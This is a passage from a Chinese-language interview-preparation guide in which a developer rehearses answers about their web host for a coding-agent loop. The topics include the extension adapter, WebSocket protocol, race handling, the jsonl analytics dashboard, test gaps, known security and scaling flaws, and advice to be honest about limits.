> 接口要接的是 `ChildSessionLaunch` 那 13 个字段：`cwd` / `storage` / `model` / `tools` / `excludeTools` / `extensionPaths` / `ambientExtensions` / `hooks` / `noSkills` / `noContextFiles` / `systemPrompt` / `appendSystemPrompt` / `onExtensionError`。**我实现的是其中一部分**——比如 `extensionPaths` 和 `ambientExtensions` 我没做，子会话不额外加载扩展，只继承父的 hook；能诚实地划出这条线，是因为我把这 13 个字段逐个对过。
>
> 还处理了几个边界：
> - **`forceForegroundSubagent`**：把 `subagent` 工具的 `async` 参数强改成 `false`。做法是包一层 `execute`，把传入的 `params` 展开后覆盖 `async` 字段。因为它的异步模式是后台跑然后通知，那套机制依赖终端 UI，我这边走不通。
> - **存储三种情况**：`storage.kind` 是 `file` 且文件存在 → 复用那个文件所在目录打开；是 `dir` → 用指定目录；否则落到 `<sessionsRoot>/subagents`（`mkdirSync` 建）。文件不存在时退化成新建，而不是报错。
> - **`metadataFromFile`**：复用已有文件时要重建 `JsonlSessionMetadata`（id / createdAt / cwd / storageVersion / path / modifiedAt），我读文件第一行的 header 再配 `statSync` 拼出来。
> - **事件翻译**：子会话内部是 harness 事件（`run_start` / `tool_start` / `tool_end`），扩展期望的是另一套名字（`agent_start` / `tool_execution_start` / `tool_result_end`…），中间有个 `mapHarnessEvent` 做映射，`tool_end` 一个事件要拆成两个发出去。
> - **生命周期**：工厂里维护一个 `live` Set，`dispose()` 时先给所有子会话打 `shutDown` 标记、再 `abort`、再 `dispose`，用 `Promise.allSettled` 保证一个子会话失败不影响其他。
> - **`detached` 标记**：detached 的子会话不参与批量 dispose（它们自己管生命周期）。
> - **`create()` 里我包了 `child.dispose`**：原始 dispose 外面套一层先 `live.delete(child)`，这样单个子会话提前结束时不会在 Set 里留垃圾。

**为什么这题值得讲**：它体现的是"**在别人的抽象上做适配**"——我不是改它的代码（改了就跟着它升级），是用它自己留的扩展点（`setChildSessionFactory`）注入实现。而且我要读懂它的接口约定（`ChildSessionLaunch` 那 13 个字段哪些必须实现、哪些可以空着），这比写新代码难。

---

## H · 前端与协议

### H1 · 前端状态怎么管？

> **没有状态管理库**。整个前端的"状态"就是一个 `ViewState`，来自服务端推送。
>
> [socket.ts](apps/web/ui/src/socket.ts) 是一个 75 行的自定义 hook `useHost()`，返回 `{state, analyse, notice, line, sendCommand, sendPrompt, reloadAnalyse}`：
> - `useEffect` 里建 WebSocket，onmessage 按 `type` 分发到三个 `useState`。
> - **断线自动重连**（800ms），`line` 状态是 `connecting` / `live` / `reconnecting`，UI 上显示连接状态。
> - 卸载时清 timer、关 socket。
>
> 组件的本地状态只有三种：侧边栏折叠（存 localStorage）、当前 agent 类型（coding / analyse，存 localStorage）、设置弹窗开不开。
>
> **为什么不用 Redux / Zustand**：因为服务端推的是全量快照，前端不需要自己算派生状态，也就不需要状态管理。所有"状态"都是 props 往下传。这是"**服务端权威**"带来的简化。

### H2 · WebSocket 消息怎么设计的？

> 双向各一个联合类型，都在 [protocol](packages/protocol/src/) 里。
>
> **上行 `ClientMessage`**，26 种，语义上分四类：
> - 对话：`prompt` / `abort`
> - 导航：`openSession` / `newSession` / `openProject` / `pickProject` / `deleteProject`
> - 配置：`setModel` / `setThinkingLevel` / `setPermissionMode` / `setSkillEnabled` / `setExtensionEnabled` / 一堆 provider/model 的增删改
> - 会话管理：`archiveSession` / `unarchiveSession` / `deleteArchivedSession` / `setSessionTitle`
> - 批准：`approveTool`（带 `remember`）/ `denyTool`
> - 拉数据：`loadAnalyse`
>
> **下行 `SocketPayload`** 只有三种：`state`（全量 ViewState）、`notice`（错误提示）、`analyse`（看板快照）。
>
> 设计上是**请求-响应不对称**的：上行是命令（26 种细分动作），下行是**状态同步**（三种里两种是旁路，主干只有 `state`）。因为响应永远是"现在状态是什么"，而不是"你的命令成功了"——前端不需要知道命令结果，它只要看状态变了。

### H3 · host 里的 meta 和 state 为什么要分开？

> 因为**刷新频率差了几个数量级**。
>
> `meta` 是"慢变量"：会话列表、项目列表、模型目录、归档列表、包状态。这些只在用户操作后变。
> `state` 是"快变量"：对话内容。**每流式一个 token 就变一次**。
>
> 如果每次都重新算 meta（要读文件系统、要读三个索引、要扫目录），流式输出会卡死。所以 [host.ts](apps/web/host.ts) 里的做法是：
> - 模块级变量 `meta` 缓存着。
> - `loadMeta(operator)` 重新计算（只在会话切换、模型切换这类操作后调）。
> - **每次推 state 时，是 `client.sub.view(meta)`**——把缓存的 meta 和当前的 lane 快照**现场拼**成 ViewState。
>
> 这个 `view(meta)` 函数是订阅时传进去的闭包：`subscribeView(() => meta, ...)`。因为传的是函数，meta 更新后下一次投影自动用新值，不需要重新订阅。
>
> 有意思的细节：**host 里到处是 `meta = await loadMeta(operator); broadcast()` 这个模式**，分布在十几个命令分支里。这是手动缓存失效——能用，但**容易漏**。如果让我重构，我会把这套换成"脏标记 + 下次投影时惰性刷新"。

### H4 · dropWatches 和 generation 是干什么的？

> 解决**订阅的生命周期**问题。
>
> 每次切换会话或换模型，`Operator` 内部的 `lane` 对象会被换掉。旧的 `ViewSubscription` 还挂在旧 lane 上——如果不管，它会继续往已关闭的连接推状态，或者更糟，推的是旧会话的内容。
>
> [host.ts](apps/web/host.ts) 的解法是 `dropWatches()`：
> ```js
> function dropWatches() {
>   generation += 1;                        // 全局代数 +1
>   for (const client of clients) {
>     client.sub?.unsubscribe();            // 全部退订
>     client.sub = undefined;
>   }
> }
> ```
> 然后操作完成后调 `rebind()` 重新订阅。
>
> `generation` 是防竞态的：`attach()` 在异步拿订阅之前先记下 `const gen = generation`，拿到之后检查 `generation !== gen` 就立刻退订并放弃。**因为 `subscribeView` 是 async 的，在等待期间用户可能又切了一次会话**，这时那个"过期"的订阅必须自己扔掉，不能装上去。
> ```js
> const sub = await operator.subscribeView(...);
> if (generation !== gen || !clients.has(client) || socket.readyState !== OPEN) {
>   sub.unsubscribe();
>   return;
> }
> ```
> 而且 `attach` 里传的 `onState` 回调也检查了 `generation !== gen`——因为**订阅本身可能已经建好了但回调还会触发**。
>
> 这是个很典型的"**异步操作 + 可变全局状态**"的竞态处理，靠的是"操作开始时快照代数，操作完成时校验"。

### H5 · 前端为什么禁止 import kernel？怎么保证的？

> 两层保证：
>
> **一、类型层面**。UI 的 [tsconfig.json](apps/web/ui/tsconfig.json) 只 include 了 `src` 和 `packages/protocol/src`，路径别名 `@protocol/*` 也只指向 protocol。所以 UI 写 `import ... from "../../packages/kernel/..."` 时，TypeScript 能解析到（因为文件在磁盘上），但**架构上不允许**。
>
> **二、构建层面**。Vite 的 alias 也只配了 `@protocol`。
>
> **说实话，这两层都不是硬隔离**——如果有人硬写相对路径 import kernel，tsc 和 Vite 都不会拦。真正拦的是 `npm run typecheck` 里的 `check-pi-imports.mjs`……但那个只检查 `pi-agent-core`，不检查 kernel。
>
> 所以这里的真实情况是：**这是一条靠代码评审维持的约定，不是自动检查的**。README 里写的是"UI 禁止 import kernel"，写的是规矩。
>
> 如果要硬化，应该再写一个类似的脚本：扫 `apps/web/ui/src` 下所有文件，出现 `packages/kernel` 就 fail。**这是我该补但没补的**。

---

## I · Analyse 看板

### I1 · 数据从哪来？

> **直接读会话 jsonl**，不埋点、不建数仓、不调外部接口。
>
> [session/analyse.ts](packages/kernel/src/session/analyse.ts) 349 行，核心是 `parseSessionJsonl(content, file, title)`：把 jsonl 全文按行切开，逐行解析成 `Draft`（一个可变的累加器），最后固化成 `AnalyseSession`。
>
> 有个性能优化值得说：`worthParsing(line)` 在 **JSON.parse 之前**先做字符串包含检查——只有含 `"kind":"entry"` / `"kind":"usage"` / `"kind":"value"` / `"kind":"header"` 的行才解析。**因为 jsonl 里有些行是又长又没用的，全量 parse 会慢很多。** 这是一个"先做便宜的判断"的优化。
>
> 并发上，`loadAnalyseSnapshot` 用 `mapPool(files, 8, ...)` 起 8 个 worker 并行读文件。`mapPool` 是自己写的（15 行），因为它要**保序**——`out[index] = await fn(...)` 保证结果数组顺序和输入一致。

### I2 · 为什么不埋点？

> 因为**埋点解决的是"跨进程收集数据"，而我的数据本来就在一个地方**。
>
> 会话 jsonl 就是完整的账本：每条 assistant 消息带 `usage`（input / output / cacheRead / cost）、每个 toolCall 带工具名、每个 toolResult 带 `isError`、`pi.result` 记录了 aborted / failed、compaction 有独立 entry。
>
> 所以看板要做的只是**聚合**，不是**采集**。加一层埋点 SDK 只会引入第二份真相，还得处理和 jsonl 不一致的问题。
>
> 代价也很直接——**jsonl 里没有的东西，看板永远看不到**。README 里专门列了张表说明哪些接不上，我列几条：
> - **技能调用次数**：技能是提示词注入，jsonl 里只有普通的 `read` 调用，区分不出来。
> - **质量 A–F 评分**：jsonl 里没有 LLM 评分也没有人工标注。
> - **credits / 账户余额**：没有各 provider 的账单接口。
> - **Cursor / Copilot 用量**：本机 agent 看不到别的产品的遥测。
> - **MCP 工具、记忆读写**：这两个模块还没接。
>
> **我特意把这张表写进 README**，因为我觉得"说清楚什么做不到"比"假装全都能做"重要。

### I3 · 解析 jsonl 的性能怎么样？

> 现在是**全量读 + 全量解析**，每次点开看板都重来一遍。会话数少的时候没问题。
>
> 有几个现有的缓解：
> - 字符串预筛（`worthParsing`）避免了对无用行的 JSON.parse。
> - 8 路并发读文件。
> - **每次只读"存活会话"**——`liveSessions()` 会过滤掉归档的，归档会话不进看板（这也是 README 里写明的：归档会话不进看板）。
>
> 没做的优化，按性价比排：
> 1. **增量缓存**：按文件 mtime + size 做 key，缓存解析结果。因为会话是 append-only 的，大部分文件没变。
> 2. **服务端缓存**：`generatedAt` 字段已经在快照里了，可以做 TTL 缓存，但现在是每次 `loadAnalyse` 都重算。
> 3. **流式解析**：现在是 `readFile` 全文进内存，大文件会有内存峰值，应该用 stream 逐行读。
>
> 会话数到几百的时候第 1 条必须做。

### I4 · 时区是怎么处理的？

> **硬编码 `Asia/Shanghai`**，用 `Intl.DateTimeFormat` 做格式化：
> ```js
> const SHANGHAI_DATE = new Intl.DateTimeFormat("en-CA", { timeZone: "Asia/Shanghai", ... });
> const SHANGHAI_HOUR = new Intl.DateTimeFormat("en-GB", { timeZone: "Asia/Shanghai", hour: "2-digit", hourCycle: "h23" });
> ```
> `en-CA` 的日期格式正好是 `YYYY-MM-DD`，`en-GB` 配 `hourCycle: "h23"` 保证是 00-23 而不是 1-12。
>
> 为什么硬编码：这是一个**本地工具**，主要用户在一个时区。做成可配置要引入时区选择 UI、要处理夏令时，收益不匹配。
>
> 但**这是个该改的设计**——至少应该从系统时区读，或者做成设置项。现在的写法和"跨时区使用"是不兼容的。

### I5 · 质量页的分数是怎么算的？

**这题要主动澄清，否则算欺诈。**

> **不是 LLM 评分，也不是回复质量评分。** README 里明确写了："现在的分数是用完成 / 中止 / 失败 / 工具错误推的操作健康度，不是回复质量。"
>
> 具体指标是从 jsonl 里能直接数的：中止次数（`stopReason === "aborted"`）、失败次数（`pi.result.status === "failed"`）、工具错误数（`toolResult.isError`）、compaction 次数。
>
> **我很在意这个命名问题**——UI 上叫"质量"其实是**误导**的，因为用户会以为它在评价模型回答得好不好。更准确的名字是"运行健康度"。改 UI 文案比改算法重要，但我现在还没改。
>
> **如果能拿到真实质量信号，我会怎么做**：加一层可选的 LLM 自评（用另一个模型给回答打分），或者让用户在对话里点赞/点踩。前者要花钱，后者要 UI 和存储。两者都比现在这个"代理指标"诚实。

---

## J · 工程化与质量

### J1 · 测试怎么写的？为什么只有 5 个文件？

**这题要正面承认。**

> 5 个文件 376 行，测的是四块**纯逻辑**：
> - [tools/policy.test.ts](packages/kernel/src/tools/policy.test.ts)（78 行）——权限判定。这是最该测的，因为它是安全相关的，而且它是纯函数（`inspectToolCall(mode, toolName, args, cwd)` 进出都是数据）。
> - [session/analyse.test.ts](packages/kernel/src/session/analyse.test.ts)（171 行）——jsonl 解析。也是纯函数，输入字符串输出结构。
> - [models/auth-store.test.ts](packages/kernel/src/models/auth-store.test.ts)（46 行）——密钥加解密和文件读写。
> - [messages.test.ts](packages/kernel/src/messages.test.ts)（67 行）——消息投影。
> - [prompt/system.test.ts](packages/kernel/src/prompt/system.test.ts)（14 行）——提示词组装。
>
> **为什么这么少，我说实话**：这个项目的开发方式是"先把功能跑通"，测试补在"逻辑复杂且容易错"的地方——权限判定和 jsonl 解析正好是这两类。**但这不是一个好理由**。
>
> 该测而没测的，按优先级：
> 1. **`scope.ts` 的 shell 解析**。它有 337 行手写的状态机（引号、转义、重定向），**这种代码不测是靠不住的**。我只测了 policy 层的判定结果，没有直接测 tokenizer 的边界情况。
> 2. **`PermissionGate` 的并发语义**。幂等结算、abort 联动、sweepGranted——这几条都有竞态风险，现在完全靠人工推演。
> 3. **`replaceSession` 的回滚路径**。错误分支从来没被执行过。
> 4. **端到端**。开一个假 provider（`pi-ai` 有 `faux-provider`，我在它的测试目录里见过），跑一轮完整对话，验证投影结果。
>
> 我的优先级判断是：**1 > 2 > 4 > 3**。shell 解析是纯函数、最容易测、风险最高，应该第一个补。

### J2 · typecheck 里跑 import 检查是为什么？

> 因为**架构约束不检查就会腐化**。
>
> 我见过太多项目：README 里写着"UI 不允许直接访问数据库"，三个月后有人赶进度直接 import 了，然后所有人都跟着 import，边界就名存实亡。
>
> 把检查放进 `npm run typecheck` 的好处是它**跟着已有的习惯走**——开发者本来就会跑 typecheck，不需要记住额外命令。而且它和 `tsc --noEmit` 并列，两个都过才算过。
>
> 脚本本身很直白：递归找文件 → 正则匹配 import → 不在白名单就打印列表 + `exit(1)`。**关键不是脚本多精巧，是它存在。**

### J3 · 类型是怎么跨层共享的？

> 三个机制：
>
> **一、`protocol` 包是唯一的共享类型来源**。`packages/protocol/src/view.ts` 定义 `ViewState` / `ViewItem` / `ViewMeta` 等；`commands.ts` 定义 `ClientMessage` / `SocketPayload`；`analyse.ts` 定义 `AnalyseSnapshot`。它们**全是 interface 和 type，没有一行运行时代码**——所以它既能被 Node 端 import（`import type`），也能被浏览器端 import，还不会被打包进产物。
>
> **二、路径别名**。Vite 里 `@protocol` → `packages/protocol/src`，UI 的 tsconfig 里 `@protocol/*` 同样。kernel 里用的是相对路径 `../../protocol/src/view.ts`（因为 kernel 不走 Vite，走 Node 的原生 TS 执行）。
>
> **三、`verbatimModuleSyntax: true`**。根 tsconfig 和 UI 的 tsconfig 都开了这个。它强制 `import type` 和 `import` 分开写——好处是类型导入**绝对不会**被误当成运行时导入，也就不会有"为了一个类型把整个 kernel 拖进浏览器包"的问题。

### J4 · 如果让你重做，你会改什么？

**这题必须准备，而且要具体。**

> 按优先级：
>
> 1. **WebSocket 加 Origin 校验 + token**（[host.ts](apps/web/host.ts)）。这是安全洞，不是优化。恶意网页能连本机 agent，我之前低估了。
> 2. **补 `scope.ts` 的单元测试**。337 行手写状态机，零直接测试，这是我最不放心的一块。
> 3. **UI 不能 import kernel 的检查脚本化**。现在只是 README 里的约定，应该像 `check-pi-imports.mjs` 一样硬检查。
> 4. **`meta` 的缓存失效机制**。现在是十几个地方手写 `meta = await loadMeta(); broadcast()`，漏一个就是 bug。改成脏标记 + 惰性刷新。
> 5. **看板加增量缓存**。按 mtime 缓存解析结果，会话多了现在的全量扫会撑不住。
> 6. **质量页改文案**。叫"质量"是误导，应该叫"运行健康度"。
> 7. **`replaceSession` 的错误处理**。回滚分支里的二次失败会吞掉原始错误。
>
> **不改的**：runtime 墙、Operator 门面、jsonl 存储、扩展 shim 方案。这四个是我复盘后仍然认为对的决策。

---

## K · 压力问题和挑刺问题

### K1 · 这不就是把 pi 包了一层壳吗？

> 如果只做界面，是。但我做的不是界面。
>
> 具体说，这几件事是上游没有、也不打算有的：
> 1. **权限门**（`hooks.ts` 217 行 + `scope.ts` 337 行 + `policy.ts` 193 行）。上游是终端工具，权限靠终端交互；我要把它变成一套可投影、可记住、可审计的模型。
> 2. **扩展适配层**（`extensions/` 1,732 行）。让终端扩展在 Web 里活着，包括替换 pi-subagents 的子会话工厂。
> 3. **密钥加密**（`models/secret.ts`）。上游的 auth.json 是明文。
> 4. **浏览器投影**（`view.ts` + `messages.ts` + `runtime/watch.ts`）。一套白名单投影和 rebase 处理。
> 5. **整个 Web 端**（6,699 行）和 **Analyse 看板**（4,078 行）。看板是完全独立的，它靠解析 jsonl 逆出了底层没文档的存储格式。
>
> 所以准确的说法是：**循环用上游的，宿主全是我写的**。而宿主才是这个产品形态的难点——因为上游是给终端设计的。

### K2 · 你的代码量有多少是自己写的？

> 15,200 行里，跟上游直接相关的只有 `runtime/` 目录（4 个文件，约 100 行）——它基本就是再导出。剩下 15,100 行都是这个项目的。
>
> 依赖也很薄：`package.json` 里运行时依赖 14 个，除了 `pi-agent-core` / `pi-ai` / `typebox` 是核心，其余是 React、Vite、ECharts、ws、jiti、react-markdown、tdesign。

### K3 · 这个项目有真实用户吗？

**诚实。别编。**

> 目前是我自己每天在用。所以它的很多设计是"为一个人优化"的：单用户、本机、绑回环、没有账号系统、时区硬编码。
>
> 我知道这些在多人场景下全是问题——比如时区、比如 `~/.piruse` 单目录、比如 WebSocket 没鉴权、比如内存里 `meta` 是模块级单例（多用户要按会话隔离）。
>
> **但我不觉得这是缺陷，这是阶段。** 单人版的正确做法是先把"一个人用起来爽"做到位，而不是提前为多用户做抽象——那样会到处是多用户假设但没人验证过。真要做多用户，我会把 kernel 抽成服务，前面加会话隔离和鉴权。

### K4 · 你觉得这个项目最大的技术难点是什么？

> **扩展兼容层**。
>
> 难点不在写代码，在**读懂别人的约定**。我要在没有文档的情况下搞清楚：
> - 一个扩展的工厂函数期望收到什么样的 `ExtensionAPI`——它有 30 多个方法。
> - jiti 的 `virtualModules` 到底在什么时机生效，能不能拦截 subpath（能，但要精确匹配所有变体）。
> - pi-subagents 的 `ChildSessionLaunch` 那 13 个字段分别是什么语义，我的实现在哪些字段上可以偷懒。
> - `setChildSessionFactory` 这个扩展点在哪调用，卸载时怎么还原。
>
> 而且这些约定**会随上游变**。我的应对是：所有对上游细节的假设都集中在一个文件里（扩展的假设在 `extensions/`，循环的假设在 `runtime/`），上游变了只改一处。
>
> 另一个难点是**权限判定**：手写 shell 解析，要处理引号、转义、管道、重定向、包装命令、解释器，还要在"太严用不了"和"太松拦不住"之间找平衡。

### K5 · 如果并发 100 个用户呢？

> 现在是单用户架构，100 个用户不是"加机器"能解决的。会先炸的地方：
>
> 1. **`meta` 是模块级单例**（[host.ts](apps/web/host.ts) 第 48 行 `let meta: ViewMeta = await loadMeta(operator)`）。所有客户端共享一份，用户 A 切项目用户 B 的界面也跟着变。这个必须改成按连接（或按会话）隔离。
> 2. **`queue` 是全局串行队列**（`let queue: Promise<void>`）。所有命令排队执行，一个用户的长任务会阻塞所有用户。
> 3. **`clients` 广播**。现在是 `broadcast()` 推给所有客户端，多用户下会互相泄露会话内容。
> 4. **`Operator` 是单例**。一个进程一个 agent，多用户要一进程多 Operator 或者多进程。
> 5. **文件系统**。`~/.piruse/sessions` 单目录，多用户要隔离。
>
> **架构上的改法**：把 `packages/kernel` 抽成一个服务（它本来就有清晰的入口 `bootHarness` 和门面 `Operator`），前面加一层路由，每个会话一个 Operator 实例或者一个 worker 进程。因为浏览器只认 protocol，这层改造**不需要动前端**——这正是当初把 protocol 独立出来的价值。

### K6 · 你踩过最大的坑是什么？

> 讲 `await` + Proxy 那个。
>
> 我写的 `namedModule` 用 Proxy 兜底未知导出，任何没实现的名字返回一个"调用它返回它自己"的桩函数：
> ```js
> const stub = (..._args) => stub;
> ```
> 看起来没问题。但扩展里如果有 **`await import(...)`** 或者 `await someExportedThing`，JS 会检查这个对象是不是 thenable——**只要它有 `then` 属性就会被当成 Promise**。而我的 Proxy 对任何属性都返回 stub，所以 `then` 返回了一个函数，于是：
> ```
> await module
>   → 发现 then 是函数
>   → 调用 then(resolve, reject)
>   → stub 返回自己（没有调用 resolve）
>   → 永远 pending
> ```
> **整个扩展加载挂死**，而且不报错——就是卡住。我查了很久才意识到是 thenable 探测。
>
> 修法是 `get` 里对 `then` / `catch` / `finally` 显式返回 `undefined`，`has` 里对 `then` 返回 false。就三行，但找出来花了我很久。
>
> **这个坑教我的**：JS 的隐式协议（thenable、Symbol.toPrimitive、Proxy 的 trap 组合）比显式 API 危险得多，因为它们在你没写的地方生效。

---

# 第三部分 · 提问与注意事项

## 可以问对方的问题

1. "你们这边的 agent 是自研循环还是用框架？如果是自研，工具调用的权限和审计是怎么做的？"——**问对方的技术栈，显得你是同行**
2. "如果我做的是宿主这一层，你们更看重建模能力还是系统设计能力？"——**探岗位的真实期待**
3. "agent 类项目在你们这边，测试策略是什么？端到端用假模型跑还是有别的办法？"——**问一个你正在纠结的问题，显示你在这上面想过**

## 回答时的四个注意事项

**一、主动说边界。** 每个话题结尾主动加一句"这块我还没做的是……"。对方最反感的是把没做的说成做了，最喜欢的是自己知道边界在哪。

**二、区分"我写的"和"上游的"。** 循环不是你的，别含糊；但宿主全是你的，要说透。含糊一次，后面所有技术细节都会被怀疑。

**三、数字要准。** kernel 7,493 行、69 个文件、15,200 行总量、5 个测试文件 376 行、21 个 shim 模块名、26 种客户端命令、12 条危险命令正则、25 项受保护文件名。**被追问时数字对不上，可信度会崩。**

**四、准备好"我不知道"。** 比如"jiti 内部怎么做模块解析的""底层 reduceLaneSnapshot 的增量算法具体是什么"——这些你没读过源码，就直说"我用它但没读过它的实现"。**比编一个强一百倍。**

## 最后：三个"必须主动提"的点

| 点 | 在哪提 | 一句话 |
| --- | --- | --- |
| **WebSocket 缺 Origin 校验** | 讲安全时主动说 | "本机回环防不了浏览器里的恶意页面，这是我复盘时认为最该补的洞" |
| **测试只有 5 个文件** | 讲工程化时主动说 | "该测而没测的第一名是 337 行手写 shell 解析" |
| **UI 不能 import kernel 只是约定** | 讲架构边界时主动说 | "这条靠代码评审维持，应该像 pi-agent-core 那个检查一样脚本化" |

**主动暴露这三个，比等对方挖出来的收益大得多**——它们证明你在复盘，而不是在背现成答案。
